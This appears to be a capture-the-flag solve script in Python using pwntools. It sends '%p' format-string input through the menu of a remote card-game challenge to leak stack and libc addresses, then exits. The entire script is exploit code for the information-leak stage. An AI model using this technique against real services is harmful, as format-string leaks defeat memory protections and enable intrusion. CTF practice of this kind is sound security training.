from pwn import *

context.log_level = 'debug'

# Connect to the remote service
p = remote("ctf.compfest.id", 7001)

# Receive initial prompt
p.recvuntil(b'>> ')

# Step 1: Raise and add a note with %p format specifiers
p.sendline(b'1')           # Choose Raise
p.recvuntil(b'Seat number: ')
p.sendline(b'1')           # Seat 1
p.recvuntil(b'Raise amount: ')
p.sendline(b'20')          # Bet $20
p.recvuntil(b'Add a note for this bet: ')
p.sendline(b'%p.%p.%p.%p.%p.%p')  # Format string to leak stack/libc pointers

# Wait for menu prompt again
p.recvuntil(b'>> ')

# Step 2: Peek at the note
p.sendline(b'2')           # Choose Peek
p.recvuntil(b'Seat number: ')
p.sendline(b'1')           # Seat 1

# Receive the leaked note
leak_data = p.recvuntil(b'\n[1] Raise', drop=True).decode()
log.info(f"Leaked note: {leak_data}")

# Remove the prefix text and split the note into tokens
note_prefix = "Player 1 took a look at their note:\n"
if leak_data.startswith(note_prefix):
    leak_data = leak_data[len(note_prefix):]  # strip the prompt text

tokens = leak_data.strip().split('.')
for i, t in enumerate(tokens):
    log.info(f"Token {i}: {t}")

# Convert first and last token to integers
stack_leak = int(tokens[0], 16)
libc_leak  = int(tokens[5], 16)  # adjust index if needed based on observation

log.success(f"Leaked stack address: {hex(stack_leak)}")
log.success(f"Leaked libc pointer: {hex(libc_leak)}")

# Step 3: Fold to clean up
p.sendline(b'3')           # Fold
p.recvuntil(b'Seat number: ')
p.sendline(b'1')           # Seat 1
p.recvuntil(b'>> ')

# Step 4: Bail out
p.sendline(b'4')
p.close()
